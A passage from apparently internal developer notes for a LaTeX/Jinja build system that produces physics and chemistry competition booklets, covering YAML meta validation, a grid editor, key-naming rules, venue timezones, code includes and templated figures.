  flow lists, so this costs nothing today and cannot shred an `eq:` entry tomorrow;
- **a `#` inside a quoted value is not a comment**, so the scan tracks quote state rather than
  looking for ` #`. Truncating a value into a comment and writing it back as one is the failure
  that has no symptom.

**Validated before it is written, by the module's own schema.** `cli.context_cls(...)` is the
class the renderer builds and `/api/evaluate` already borrows, so a tag outside `VALID_TAGS` is
refused with the schema's own message instead of surfacing at the next build. The order is
assign, validate, write, so a refusal leaves the file untouched; a module with no standalone
renderer has no schema to ask and the response says `validated: false` rather than implying one
passed. Two details of the message: `schema` builds it outside in, so the **last** line is the one
naming the value that offended (`valid_tag('bounce') should evaluate to True`) and the first says
only `Key 'tags' error:` -- the opposite of what `one_line` wants everywhere else. And
`Context.validate` pprints the data and the whole schema to stdout under a `[FATAL]` before
raising, which is right for a build and is fifty lines of noise per mistyped cell, so the route
redirects it.

**The vocabulary is offered, not just enforced.** `/api/audit/vocabulary/<module>` serves the tag
set with each tag's gloss -- `oscillation` against `pendulum` is an umbrella and its narrower tag,
and the gloss is the only thing that says so at the moment somebody is choosing -- and every name
already credited anywhere in the module, **with its count**. The counts are the point: a tag
outside the vocabulary is refused by the schema, while a misspelt *name* is refused by nothing at
all, and `Kvík` at 207 beside `Kvik` at 1 is the only thing that says which is the person. The
attribute is `NabojStandaloneContext.tag_vocabulary`, asked for by name so the editor still names
no module.

### Enter is the only thing that writes

**A cell that loses focus is not an instruction to overwrite a file.** The first version of this
committed on blur, reasoning that losing a keystroke to a stray click is the thing a grid must
never do -- which is true, and is an argument for not *discarding* on blur, not for saving. A
click lands wherever the eye went. So the rule is one sentence: **Enter writes; nothing else
does** -- not blur, not Tab, not switching volume, not closing the tab.

A cell left with text in it stays **open and unsaved**: nothing reaches the file and nothing is
thrown away, the cell goes amber, and a band at the top of the page counts them and names the
first. Escape asks twice, because one keystroke between typing and losing it is not enough.

The rest follows from that one rule, and each piece is a *close* that has to be handled rather
than allowed to happen:

- **A redraw takes every open cell down with it**, so a sort, a filter or a finished build check
  waits and says so, and runs by itself the moment the last cell settles. It waits on a request
  in flight as well as on unsaved text: a row rebuilt mid-save would show the old value and then
  never hear the answer.
- **Leaving the volume** is refused by name, and the hash is put back.
- **Closing the tab** is a `beforeunload`.
- **A save the server refuses reopens the cell** with what was typed, unsaved, with the schema's
  own complaint on it. The alternative -- the old behaviour -- left the new value sitting in a
  red *resting* cell, which is a cell claiming to show what is on disk while showing something
  else. The only value a resting cell may show is one the server confirmed.

**Typing a character at a resting cell opens it, seeded with that character**, the way a
spreadsheet does: otherwise bulk entry costs an Enter to open and an Enter to save, and the
opening one carries no information. It replaces what was there, and Escape twice brings it back.

**All four arrows move a resting cell's focus**, and `step(td, rows, cols)` is one function for
both axes because the only difference is which index moves. Down the column is the axis bulk
entry runs along -- the same key for forty problems -- and across the row is the other thing
people actually do, since the three author roles sit side by side and are usually filled in
together. It **walks past what it cannot edit** rather than stopping at it: a problem with no
`meta.yaml` puts a plain cell in the middle of a column, and sideways it is what carries the
caret from `difficulty` back to `tags` in one keypress instead of eleven, over the read-only
status marks and per-language file cells in between. In an *open* cell the arrows belong to the
caret, and the vertical pair to the completion list.

Two bugs made the old Enter do nothing at all, and both are worth knowing because neither is
visible by reading one handler:

- **A keydown in the open input bubbles to the cell**, and by the time it arrives `commit` has
  closed the editor -- so a guard of "is a cell open" reads false and the cell's own handler
  reopened the cell it had just written, swallowing the step to the next row. The guard is
  `e.target`, which cannot go stale during a dispatch.
- **The completion list preselected its first item**, so Enter meant *take this suggestion* and
  never reached the cell. On a column with a vocabulary -- which is to say both of the columns
  this editor exists for -- the one key that writes could not be pressed. Nothing is
  preselected now; the list is something you step into with an arrow key.

**`grid.js` was not in `_ASSETS`**, so editing it busted no cache and the browser went on running
whatever it had. That is the third time a stale asset has read as a code fault here; the list in
`tools/editor/app.py` is the thing to add a file to.

### Which quote character a new value takes

The old value's own, else **its siblings'**, else the file's majority, else `'`.

The sibling step is not fussiness. An empty list carries no quote character, and filling in an
unrecorded author is most of what this editor does, so the fallback decides the style of nearly
every write. `29/drenched` is the case: giving its empty `solution:` a name wrote `["Mirko"]`
beside its own `idea: ['Kvík']`, because that file's majority is fifteen double-quoted `derived:`
expressions against nine single-quoted scalars -- a majority made of a different *kind* of scalar
entirely. The sibling keys under one parent were written by one hand in one style.

**And the counting has to see a flow list.** Counting `: "` against `: '` finds no evidence at
all in `idea: ['Kvík']`, which is the exact shape of every sibling the author columns have, so
the votes count `[`, `, ` and `: ` as openers alike.

The 1374-meta no-op gate cannot catch any of this, which is worth remembering before trusting it
again: it only ever *replaces* a value that is already there, and such a value carries its own
quote character. The whole fallback is exercised only by the writes the gate does not make.

## A meta's content keys are actually validated now

`values:`, `derived:`, `eq:`, `blocks:` and `words:` are checked against
`StandaloneContext._schema`, and until recently **none of them was**. The keys were written
`dict[ValidIdentifier, str]`, and enschema reads a subscripted generic as a *callable* — it
validates by calling it — so the whole check was "can this be passed to `dict()`". Neither the
key pattern nor the value type was looked at, for any of the five.

What that let through, each failing much later and somewhere else: a `derived:` entry holding a
number rather than an expression; an `eq:` key that is not an identifier; a `words:` term with a
bare string where its languages belong; and a `values:` entry with a misspelt `magnitude`, which
surfaced as a bare `KeyError: 'magnitude'` out of a constructor with nothing in it to say which
entry of which file was wrong.

They are written `{K: V}` now, which does validate, and a `values:` entry's own keys are spelled
out in `VALUE_ENTRY` — exactly the keywords the constructor takes: `magnitude` (required, and
`Or(int, float)`), `unit`, `symbol`, `digits`, `exact`, `si_extra`, `force_f`, `aliases`. Three
details worth knowing:

- **The mapping form goes last in the `Or`.** That is the alternative whose error gets reported,
  so a misspelt key fails as `Missing key: 'magnitude'` instead of `should be instance of
  'PhysicsConstant'`, which names the one form nobody wrote.
- **`magnitude` may not be a string**, which is what catches the `1e15` trap above at the key
  that caused it. The *entry* may still be a bare string — that is the documented way to pass
  LaTeX through — and a bare number is a dimensionless given written in one line.
- **`unit:` with nothing after it is dimensionless** and stays legal; that is how a ratio or a
  coefficient of friction is written.

Every `meta.yaml` under `source/` — all 2524 of them, 961 with content keys — was validated
against the new schema before it landed, and none failed. That check is not optional, for the
reason reserving `w` once broke eight problems.

**The same trap was still live in naboj's own problem schema**, and has been fixed the same way.
`authors:`'s three roles, `tags:` and `similar:` in `modules/naboj/builder/renderer.py` were each
written `Or(list[str], [])` — so `list[str](value)` succeeded for anything iterable and the check
was "is this iterable". They are `[str]` now, which does match an empty list; the `[]` alternative
was there because `Or(list[str], …)` looked as though it would not.

The cost was worst on `tags:`, where it meant **`valid_tag` had never once been called**: a bare
`tags: 'kinematics'` validated, so nothing in `VALID_TAGS` was ever enforced on anything. All 1373
problem metas under `source/naboj` were validated against the tightened schema before it landed
and none failed, and `TestTheProblemSchema` in `core/tests/test_renderer.py` pins it — six of its
nine cases fail against the old spelling, and the other three are the quiet half that must keep
passing, because an empty list and an absent role are how a problem says *unrecorded*.

### A content key is named `symbol_subscript`, never camelCase

`values:`, `derived:`, `eq:`, `blocks:` and `pictures:` are the five mappings whose keys an author
types once in the meta and then writes again at every call site. They are spelled in snake_case
with a physics symbol at the head wherever the quantity has one: `m_person`, not `mPerson`;
`T_air`, not `tempAir`; `v_fast`, not `speedFast`; `rho_Al`, not `densityAl`. Where there is no
symbol, the words stay words: `gain_from_power`, `inertia_factor`, `belt_solution`.

**It is a naming rule and it is also a label rule.** An `eq:` key becomes `{#eq:<pid>:<key>}` and a
`pictures:` key becomes `{#fig:<pid>:<key>}`, so the spelling is read by whoever writes a crossref,
not only by whoever reads the meta.

**993 keys were swept on 2026-11-15** — 272 `values`, 275 `derived`, 246 `eq`, 145 `pictures` in
`phys`, `chem` and `test`, plus three terms in a `words.yaml`. 4464 of the 4920 rendered files came
back byte-identical and the other 456 differed only in a label; converted to TeX, those 456 differ
only inside `\label{}`, which carries no ink. The audit was 2396 findings before and 2327 after,
and the whole of that −69 is the trailing-whitespace sweep in the same tree.

`camelcase-key` reports the next one. Four shapes look like camelCase and are not, and each is
quiet **by name** rather than by accident, because every one of them is in the sources:

- **a chemical formula after its symbol** — `m_NaCl`, `n_KMnO4`, `V_H2O`, `M_CaOH2`, `M_KClO3`. The
  capital belongs to the element and lowercasing it spells a different substance. Only a segment
  that reads as two or more element symbols is exempt, so `mNaCl` — the same name with the
  underscore missing — is still reported, and the underscore is the fix.
- **a quantity whose own name carries the capital** — `pH`, `pOH`, `pKa`, `pKs`.
- **a differential, which keeps its symbol attached** — `dT`, `dL`, `dU`, `dx`, `dEp1`. `d` is an
  operator, not a symbol with an index, so `d_T` would be claiming the quantity is called *d*
  with an index *T*. The underscore is left to do the other job, separating a numerator from a
  denominator: `dB_dt` is dB/dt and `dW_dF` is two differentials in one relation.

- **a symbol carrying a short index** — `v0`, `R1`, `Tv`, `MH`, `tA`, `pV`, `deltaT`, `etaJ`. See
  below: a key is a variable name, and an index of one character rides on its symbol.

A digit before a capital is not a hump at all, so `M_M2O` (an unknown metal's oxide) and `rel_2I`
(a coefficient) never reach the test.

#### A short index rides on its symbol; a word index keeps the underscore

`v_0` is written **`v0`**, `T_v` is **`Tv`**, `t_A` is **`tA`**, `\Delta T` is **`deltaT`** — a key
is a variable name, and an index of one character belongs to the symbol it indexes, the way the
subscript does on the page. The underscore is kept for an index that is a *word*: `m_person`,
`T_air`, `centroid_x`, `board_v`, `rate_A`. A **word base** is the test, not the index's own shape.

**163 keys were joined on 2026-11-16** — 43 `values`, 71 `derived`, 49 `eq` across `phys` and
`chem` — and 789 of the 859 rendered files came back byte-identical, the other 70 differing only
in a label; converted to TeX all 70 differ only inside `\label{}` and `\ref{}`. No crossref was
left pointing at an old label. It partly **reverses** the 2026-11-15 sweep, which had split `tA`
into `t_A` on the hump rule; `RE_HUMP` now needs a character after the capital, so `deltaT` is
quiet and `tempAir`, which runs on past its capital, is not.

Three things the join settled, each of which cost a render:

- **The underscore was carrying the symbol.** A `values:` entry with no `symbol:` prints its *key*,
  so `c_0` printed `c_0` and the joined `c0` printed `c0` — a wrong symbol on the page, in
  `chem/04/zinkový-plech`. 28 entries now declare the symbol they were spelling implicitly, which
  is where it belonged: a symbol is declared on the quantity.
- **Two names that differed only by the underscore were two names.** `25/emergency` had
  `values.v0`, the given in km/h, beside `derived.v_0`, the same speed in m/s feeding the table;
  joining made them collide and the renderer said so. The given is `v_init` now and the series
  keeps `v0`…`v5`.
- **A differential is not a symbol with an index**, so `dT_h` was left alone. `d` is an operator and
  `dTh` would read as d(Th) — the same reason the differentials keep their `d` attached above.

**That last one cost a correction.** The first pass split every differential — `dT` to `d_T`,
`FDiffW` to `d_W` — and seven problems had been writing `dT`, `dL` and `dU` all along, three of
them declaring `symbol: '\FDiff{T}'` outright. They were never camelCase, and splitting them
asserted something false about what the symbol is. They are back, and everything the sweep
renamed out of the `\FDiff`/`\UDiff` family joined them: `dW`, `dV`, `dx`, `dy`, `dp`, `dh`,
`dT2`, `dT_h`, `dW_dF`.

Two things the sweep settled that a regex could not. **A symbol-soup `eq:` key is not worth
transliterating**: `GMmRh`, `MgL2cosalpha` and `existscinabFc` were mnemonics made of the
equation's own characters, and `G_mm_Rh` would have been the same mnemonic with underscores in it.
They became `grav_force`, `torque_balance` and `bolzano`. And **a key is renamed in every language
at once** — the key lives in the meta, the call sites do not, so renaming `sk` alone leaves `en`
calling a key that is gone and the build says so immediately.

One thing it deliberately did not touch: `fig:puzzle:puzzle_solution` in `chem/01` and
`fig:ht-conundrum:diagram` in `phys/22` were each defined twice in one document, because one
`pictures:` key was used by both a solution and an answer. That was true under the old names and
was LaTeX's `multiply defined` warning rather than a naming defect -- see *One key is one label*
below, which is where it was settled.

## A venue says where it is; the volume says when it begins

`start:` in a volume's `meta.yaml` is **the instant the envelopes are opened, in UTC**, and it
is the only place that instant is written. A venue declares `timezone:` -- a real IANA zone,
checked against the tz database rather than against a list of ours -- and what
its instructions print is that instant on its own clock.

**Which database is pinned, not inherited**: `tzdata` is a dependency for this one reason.
Debian 13 moved the backward-compatibility links into a separate `tzdata-legacy` package, so
`/usr/share/zoneinfo/CET` and `Europe/Uzhgorod` stopped existing and `available_timezones()` fell
from 599 names to 486 -- which would mean a venue meta validating for one developer and being
refused for another. All 111 venues name a canonical zone, so it surfaced as two failing tests
rather than a broken build; `test_a_deprecated_link_is_still_a_zone` is the canary and goes red if
the dependency is dropped. One `11:30 CET` becomes 11:30 in
Bratislava, 10:30 in Lisbon and 12:30 in Uzhhorod with nobody writing it three times.

**The conversion needs the volume's `date:`, and that is not pedantry.** An offset belongs to an
instant, not to a place: Náboj runs in November under CET and chem in April under CEST, and
Moscow was UTC+4 from 2011 to 2014, so volumes 21 and 22 convert differently from the same
zone. `local_minutes` in `modules/naboj/builder/contexts/hierarchy.py` is the whole of it, and
`BuildableContextVenue.populate` hands the result to the templates as `venue.start` -- already
local, because every language's `instructions-inner.jtex` prints
`(* venue.start // 60 *):(* venue.start % 60 *)` and a contestant reads the wall.

**A venue's own `start:` is an exception, not a restatement**, and it is UTC too -- `26/bratislava`
begins at 12:15 local and says `start: 11:15`. 102 of the 117 venue metas used to repeat the
volume's local time for no reason, and the 15 that meant something else by it were **discarded**:
`populate` overwrote every venue's start with the volume's, so `28/lisboa` printed 11:30 for the
four years its meta said 10:30, and the `if 'start' not in ...` fallback below that line could
never run. Both are gone.

**Write the clock unquoted and without a leading zero.** `11:30` is YAML 1.1 sexagesimal and
loads as the integer 690, which is what the schema wants; `'11:30'` is a string and is refused,
and `09:30` is *also* a string -- sexagesimal needs a non-zero first digit -- which is refused
with it. Write `9:30`. That one bit the migration: ten metas came back as strings and every
volume they belonged to stopped validating.

### `language` is two different objects, and `base-booklet.jtex` is shared

A venue document and a language document both extend `modules/naboj/templates/base-booklet.jtex`,
and **`language` does not mean the same thing in the two**:

| built by | `language` is | keys |
|---|---|---|
| `language.py` | the language *meta* | `booklet`, `id`, `name`, `rtl`, `translators` |
| `venue.py` | the i18n *descriptor* | `cref`, `full`, `id`, `latex`, `locale`, `native`, `quotes`, `rtl`, `siunitx`, `typography`, `words` |

They overlap on `id` and `rtl` and nowhere else. So any line in the shared base that reaches past
those two works in one document family and raises `MissingVariablesError` in the other — and only
when somebody builds a venue, which is rarely.

**That is not hypothetical; it cost every venue in the repository.** The colophon was added to
`base-booklet.jtex` on 2026-11-19 and reached for `language.booklet.contents` and `language.name`,
so all 152 venue `.tex` edges — `instructions` and `answers-modulo`, every volume — died on
`Missing variables in instructions.jtex: ['name', 'booklet']` the same day. Nothing noticed,
because the tests do not build and nobody built a venue for a day.

**Only a booklet has a colophon**, so the fix is where the apparatus lives rather than a guard on
the expression: the savebox, the `\AtBeginDocument` hook, `colophon_base` and
`\fancypagestyle{colophon}` are a `(@ block colophon @)` that `booklet.jtex` fills and
`base-booklet.jtex` leaves empty. A venue document never asked for the style anyway —
`\thispagestyle{colophon}` is in `blocks/booklet/footer.jtex`, which only `booklet.jtex` includes,
so the venues were defining a style they could not use. Volume 29's `booklet.tex` is byte-identical
across the move apart from the build timestamp.

`colophon_base` itself is worth knowing when touching this: it is the *page style the colophon
inherits from*, through fancyhdr 4's optional base argument, picked as the last section the
booklet actually contains — answers, else solutions, else problems, else `naboj`. The colophon is
the last page's footer, and that page's running head belongs to the section it ends in; built on
`naboj` it would drop the `Výsledky` beside the logo.

### The ancient volumes' venues are reconstructed, and say so

`02`-`19` carry a `bratislava-junior` and a `bratislava-senior` apiece, written from `29`'s
pair. Nothing records where those years ran or who ran them, so each meta opens with a comment
saying it is a reconstruction, and **`orgs:` is left off** -- it is optional, and two living
people's names under a year they were not at is the same mistake as an invented author.

**`evaluators:` is 5, not `29`'s 8.** Eight is the current number and nothing before it; five is
what the two volumes that record one say outright, `19` and `20` both telling the teams *vydeľte
číslom 5*. The rule behind that is worth stating, because the next volume will meet it -- **a
venue's number has to agree with the instructions printed from the same directory.**
`answers-modulo.pdf` splits the problems `evaluators` ways and `instructions.pdf` tells the teams
which divisor to use; the two are handed to the same room. `02`'s instructions take the divisor
from the meta and do the arithmetic from it, so they now read *vydeľte číslom 5* and
*17 = 2 + 5 · 3*.

**`20`-`25` are deliberately not done.** Their 39 venue metas are stubs of the same unbuildable
shape -- missing `id`, `code`, `language` and `evaluators`, and mostly carrying a `number:` the
schema does not admit -- but those years ran in six to nine real cities, so they are a reading job
and not a copying one: the volumes' own `instructions-inner.jtex` state the evaluator count, and
`26` onward hold the `id` and `code` for most of the same venues. Writing Bratislava over them
would be inventing history rather than filling a hole. **41 phys venues cannot be built today**,
those 39 and `26`'s own `bratislava-junior` and `-senior`, which are complete but for a
`min_extra_teams: 1` that nothing else in the corpus writes and the schema refuses by name; chem
has five more and `test/00` one, each missing only `timezone`.

**`instructions.jtex` uses `\protectedInput`, not `\input`.** The content half of that document
is per *language*: `venue.py` renders `languages/<lang>/instructions-inner.jtex` and skips it with
a warning where the venue's language has none, so the template was asking for a file nobody had
written -- an `Emergency stop` and a red build, with nothing anywhere saying what was missing.
Sixteen of the eighteen volumes have no instructions in any language, because nothing records what
the rules of Náboj were in 2000. The red `Missing file` box is the right answer for a hole that
cannot be filled, and the swap is a no-op where the file is there: all 23 of `29`'s instructions
PDFs are textually identical across it.

## Reusable text: `blocks:`

A meta's four content keys each do something to what they hold, and until recently there was
nowhere to put text that should simply come back as written:

- `values:` — a given quantity. A bare string does pass through verbatim, but the name then
  claims the text is a number the statement gives.
- `derived:` — evaluated as a **Jinja expression**, in document order. Anything with two
  statements in it fails as `TemplateSyntaxError: chunk after expression`.
- `eq:` — wrapped in a `MathObject` and printed with an `{#eq:<pid>:<key>}` label attached.
- `blocks:` — **verbatim, namespaced**, reached as `(§ blocks.setup §)`.

The case it exists for is a gnuplot preamble. `FKS/42/1/1/03` plots three curves from one set of
axes, so its `normal.gp`, `abnormal-first.gp` and `abnormal-second.gp` each open with
`(§ blocks.setup §)` and add a single `plot` line. Two details matter when writing one:

- **`|`, never `>`.** A folded scalar collapses newlines into spaces, and gnuplot wants one
  directive per line — folded, the whole preamble arrives as a single unreadable line.
- **Tags inside a block are expanded by the second pass**, which is what lets the preamble write
  `tcold = (§ tcold.mag §)` and stay in step with the `values:` above it.

It is namespaced rather than spread into the top-level namespace, for the reason `words` is: a
block shadows nothing, so it may be called anything — `blocks.g` and the constant `g` coexist,
and a test says so. `blocks` itself is in `RESERVED_NAMES`, so no `values:` entry may take the
name. Adding it there was checked against every meta under `source/` first; reserving `w` once
broke eight problems, which is why that check is not optional.

## A code listing: `include()`

A solution that walks through a program shows the program, and the program is a real file —
the build copies every `source/seminar/<round>/<problem>/*.py` into `output/` for the reader to
download. So the listing must *be* that file, not a second copy of it that goes stale. Write the
fence and include it:

    ```python
    (§ include('vetranie.py') §)
    ```

The path is relative to the file the tag is written in, so it names the `.py` sitting beside the
`solution.md`. Inside a list item, chain Jinja's own `indent` exactly as an equation does:
`(§ include('x.py')|indent(4) §)`. Like `blocks:`, the text comes back as written and the second
pass expands it, so an included file may itself carry tags; unlike `blocks:`, a missing file
raises rather than resolving to nothing, because an empty code block compiles perfectly and
prints nothing.

This used to be `pandoc-include`'s `!include <file>` directive. That filter was dropped for the
warnings it emitted and nothing replaced it, so `FKS/39/1/2/05`, `40/1/3/07` and `40/2/1/05`
printed the literal line `!include kaboom.py` where the code belonged — and could not have shown
it anyway, because `Shaded` and `Highlighting` were undefined and those rounds never compiled at
all. Doing it in the renderer rather than in a filter means the code arrives before pandoc reads
the document, so it is syntax-highlighted like any other fenced block.

Three things the TeX side had to learn, all of them in `core/latex/`:

- **`Verbatim` does not report an overfull line.** It sets each one in a box it never breaks and
  never complains about, so a listing wider than the page walks off the paper in silence —
  `kaboom.py`'s longest line is 107 characters against about 98 that fit at 12pt. `Highlighting`
  therefore takes `fontsize=\small` and, through `fvextra`, `breaklines`/`breakanywhere`: anything
  still too wide wraps with a visible hookrightarrow instead of disappearing.
- **The monospace font takes no `tex-text` mapping.** That mapping is what turns `"` into `”`,
  `'` into `’` and `--` into an en dash — right for prose, and fatal in code, since the printed
  program will not run. It happens inside the font, so neither the Markdown nor the TeX shows it.
  `\setmonofont` in `fonts.tex` passes an empty `Mapping` to opt out.
- **Pandoc's highlighting macros are ours to supply.** `core/latex/highlighting.tex` is pandoc's
  own default block taken verbatim, so an upgrade can be diffed against it.

And one trap that only matters now that a listing can be a real file: **a line beginning with `%`
is a comment and is deleted**, by `RegexReplacement(r'^%.*$', …)` in `convertor.py`'s `pre_regexes`.
That rule is blind to fences, so it eats the comments out of any language whose comment character
is `%` — MATLAB, Octave, Erlang, PostScript, TeX — and leaves a blank line in their place, with no
warning. Python and gnuplot comment with `#` and are unaffected, which is every listing in the
repository today.

## A picture is a template too

A `.tikz` or an `.svg` goes `source/ → render/ → build/`, the way a `.gp` always has, so a drawing
can print the number its `meta.yaml` computes instead of one typed in by hand. Same context, same
filters, same two passes. The `meta.yaml` **beside** the picture is the context -- there is no
search upwards, and a picture with no meta next to it fails rather than rendering against nothing.

It also means a picture no longer needs to live in a translation directory, because it can ask for
`(§ words.x §)` itself. `johan-august/sk/puzzle.tikz` was the only one in the repository that did
and has been moved up beside its meta; the build's `pathlang` keeps the case and it should stay
empty.

**The block and comment tags move, because the defaults are the formats' own punctuation.**

| | Markdown, `.jtex`, `.gp` | `.tikz`, `.svg` |
|---|---|---|
| variable | `(§ x §)` | `(§ x §)` — unchanged |
| block | `(@ for … @)` | `(@§ for … §@)` |
| comment | `(# … #)` | `(#§ … §#)` |

`§` hugs the content in all three, and the character outside it says which tag it is. It has to be
this way round: `(§@` reads better and does not work, because Jinja matches the variable tag first
and leaves the `@` behind as *unexpected char*.

The two collisions are not hypothetical and not spellable-around:

- **`(#` is how SVG refers to anything it defines** — `url(#linearGradient42)`, `url(#Arrow1Mend)`,
  and the same for every clip path, mask and filter. **11081 of them across 2006 files**, 792 of
  those files in a module that builds. Jinja opens a comment on the `(#`, finds no `#)`, and the
  render dies on *Missing end of comment tag*.
- **`(@` is chemfig's arrow between named nodes** — `\arrow(@c2--c4){0}[-90]`, in two live
  chemistry pictures.

`.gp` is deliberately left in the Markdown dialect: gnuplot comments with `#` but never writes
`(#` or `(@`, so it has nothing to dodge, and the gnuplot templates that already carry tags would
have to be rewritten for nothing. `core/builder/renderer.py`'s `PICTURE_SUFFIXES` is the whole
rule, and `renderer_for` is tested in both directions.

**What an SVG can hold is narrower than what a TikZ can.** TikZ is LaTeX, so `(§ v.eq §)` typesets
properly. SVG text is set by `rsvg-convert` with system fonts, so the same tag prints the literal
string `v = \qty{10}{\metre\per\second}`. Nothing enforces it; the backslashes on the page are the
signal.

**`|txt` is the filter for that case** — a quantity written out, unit and all, with no TeX in it:

| | emits | for |
|---|---|---|
| `(§ v §)` | `\qty{3}{\metre\per\second}` | Markdown, `.tikz`, `eq:` |
| `(§ v\|txt §)` | `3 m/s` | `.svg`, a `.gp` axis label |
| `(§ v\|txt2 §)` | `3.00 m/s` | the `txt0`–`txt9` family, as `f0`–`f9` |
| `(§ const.gravity\|txtg §)` | `6.6743×10⁻¹¹ m³/kg/s²` | `g` notation, for anything `txt` would write as `0.0000000000…` |

The unit comes from **pint's own `~P` spec**, not a table of ours: short symbols, Unicode
superscripts for powers, `/` for division, `⋅` for multiplication. A table here would have to
carry every unit the sources use and would drift from the registry the values are built in. The
*magnitude* is ours, through the same `format_float` the `|f` family uses, so `|txt` and `|f`
agree about how many figures a value has where pint would print `3.0`. An exponent is superscripted
too, because `6.674e-11 m³⋅kg⁻¹` reads as two notations bolted together.

A bare degree closes up — `45°`, not `45 °` — mirroring `__format__`'s `\ang`; a rate of degrees
does not, so `30 deg/s`. `°C` keeps its space, as SI wants. `core/filters/plain.py` is the whole
of it.

A range, a list and a product print the way the booklet prints them, with the separators read off
`core/latex/siunitx.tex` rather than chosen: `75 cm – 77 cm`, `1 m, 2 m, 3 m`,
`3 cm × 4 cm × 5 cm` — en dash with spaces, comma and space, and units repeating, which is what
`range-units` and `list-units` are both set to.

**A range rounds to nearest here and outward in `__format__`, and that is the one place the two
disagree.** Outward rounding exists for `answer-interval.md`, which is the set of answers a marker
accepts — rounding its ends to nearest shrinks that set and turns away correct work, which is the
`29/bouncy-v` defect. Nothing `|txt` prints is an answer: a range in a drawing labels a span, and
moving its ends outward would claim a width nobody measured. Both behaviours are asserted in
`core/tests/test_filters.py`, so neither can be "fixed" into the other by accident.

Two things `|txt` inherits rather than fixes. pint normalises denominators, so water's heat
capacity is `4180 J/K/kg` — the same parked question as the siunitx side. And a unit the
arithmetic produced is the unit you get: `omega * R` is `3 m⋅rad/s`, so write `.to('m/s')`, which
is what `29/curveball`'s own `eq:` entries already do.

**Only reach for it where there is no TeX.** In Markdown, in a `.tikz`, in an `eq:`, `siunitx` is
better at this than a string can be — it sets the thin space, keeps number and unit on one line,
and matches the rest of the booklet.

Three more things about SVG specifically:

- **It does not reflow.** Text is absolutely positioned, so a substitution wider than the
  placeholder overflows or collides with whatever is beside it. 452 texts in `phys` are
  `text-anchor: middle` or `end` and tolerate it; the rest do not. Size the placeholder for the
  widest value the tag can produce.
- **The editor is safe, and was checked rather than assumed.** Inkscape keeps the payload as plain
  UTF-8 inside a `<tspan>`, so a tag typed with the text tool survives a save and still renders;
  a round trip through Inkscape 1.4 was run on a real drawing. Of 2373 tspans in `phys` only 9 use
  per-character kerning, and even those keep the string whole. The tag is consumed before
  `rsvg-convert` ever runs, so `§` needs to exist only in your editing font.
- **Text converted to paths loses the tag silently** — the one failure here with no symptom at all.

Nothing in the repository carried a tag when this landed, so the conversion had to be a no-op, and
was: of 1070 pictures rendered, 1059 came back byte-identical and 11 differed only by a stripped
trailing blank line, which is inert in both formats. The one picture that did not render,
`seminar/FKS/40/2/3/06/basket.svg`, failed on its problem's `meta.yaml` writing `value:` where the
schema wants `magnitude:` — that meta has never loaded and its `problem.md` fails the same way.

Sharing one drawing between two problems is a **symlink**, not an `include()`: the two can end up
in different volumes, and a path written into the text is the fragile half of that.

## A figure is a meta entry: `pictures:`

An include written out by hand types four things, three of which are facts about the *drawing*
and were therefore typed once per language:

```
![Lano visiace cez kladku](hanging.png){#fig:hanging-rope:hanging height=40mm}
```

Those three move into the meta, and the key becomes the label:

```yaml
pictures:
  hanging:
    file: hanging.png
    height: 40mm
```

```
(§ pictures.hanging §)                        the default size, captioned by the file's rule
(§ pictures.hanging('Lano cez kladku') §)     a caption, which stays per-language
(§ pictures.hanging(height='55mm') §)         one language needs the room, visibly
```

**The key is the label**, and that is the whole bargain. 440 of the repository's 869
hand-written figure labels did not follow `fig:<pid>:<key>` -- 336 had no key part at all, 104
a key that is not an identifier, and `fig:letna-skola` did not even match its own problem id --
against about 1 % on the equation side. A wrong figure label is silent until a crossref resolves
to nothing.

**The size is a default, not a rule, and the overrides are deliberate.** 173 drawings print at
different sizes in different languages, and that is tuning somebody did on purpose: a tear-off has
a fixed height, translations do not have equal line counts, and the drawing is the only thing on
the page that can give. **Do not collapse them to the default.** The shape of the set says the
same thing -- 79 of the 173 are within 1.2× and only 26 exceed 1.5×, which is what careful fitting
looks like and not what drift looks like.

What the default buys is therefore not uniformity. It is that the common size is written once, and
that a language which needed different room says so in one visible place instead of being one of
six numbers nobody can compare.

**A drawing's file name describes what it draws, and is not the problem's name.** `fragmentácia`,
`mechanizmus`, `produkt`, `reakcia`, `distances` -- `chem/03/eschenmoser` carries five drawings and
the names are the index. The problem's own name is the one word that cannot distinguish two of
them, which is why `phys/19/capacitors` ended up with `capacitors.svg`, `capacitors1.svg` and
`capacitors2.svg`, three files of which only the first says anything and it says the obvious.

Most of the corpus already does this -- 109 of the 488 problems that carry a drawing name one
after the problem, and 49 of those hold more than one. **That is not a sweep to run.** A name is
worth changing when somebody is in the file for another reason; renaming 49 drawings to tidy them
moves every `pictures:` entry that names them for nothing.

It matters more under `pictures:` than it did before it, because the meta key and the file name
are now two separate chances to say what a drawing is. `29/sinking` spends neither:
`sinking: {file: sinking.svg}` and `sinking_solution: {file: sinking-solution.svg}` repeat the
problem's name three times over. A described file makes the key's job obvious.

### `th:` is the other axis, and it is per *document*

`height=` is per language. The tear-off needs the other one: a problem sits there in a fixed-height
minipage -- 94mm for phys, 143mm for chem -- where a booklet column is free-flowing, so a drawing
sized for the booklet can push a tear-off problem out of its box. Write the second size and nothing
else changes:

```yaml
pictures:
  rollercoaster:
    file: rollercoaster.svg
    height: 48mm
    th: 30mm
```

or `(§ pictures.rollercoaster(height='48mm', th='30mm') §)`. A figure that declares none prints
its `height` in every document, which is what all 2003 of them do.

**The two tear-off keys are spelled short, `th` and `tp`**, because they are written at a call
site beside a `height=` and a long name there buries the number it carries. They are the only
abbreviated keys in a meta, and they are abbreviated once -- there is no long alias, since two
spellings of one key is how a corpus comes to hold both.

**A call site may set `height`, `th` and `tp`, and a keyword it does not know is refused by
name.** The meta has always been validated -- `PICTURE_ENTRY` names every key an entry may
hold -- and the call site was the one place nothing looked: `Picture.__call__` merged any
keyword into the attribute block as written, pandoc's writer dropped the attribute it had
never heard of, and only the two tear-off keys make the Lua filter rebuild the option list at
all. Measured: `(§ pictures.x(tearof_height='30mm') §)` converted to
`\insertPicture[width=\linewidth,height=40mm,keepaspectratio]`, so the drawing printed its
booklet height in a 94mm box with no message anywhere. `Picture.OVERRIDABLE` is pinned against
`PICTURE_ENTRY` in both directions, so a key added to one and not the other fails the suite.

**It cannot be settled when the figure is rendered, and that is the whole reason it works the way it
does.** One `problem.tex` is built and *every* document inputs that same file -- `blocks/problem.jtex`
for the booklet and `problems.pdf`, `blocks/tearoff/problem.jtex` for the tear-off, character for
character the same `\protectedInput` path, and Ninja would refuse a second rule for the same output
anyway. So the renderer is not in a position to choose, and both sizes are carried into the TeX
instead.

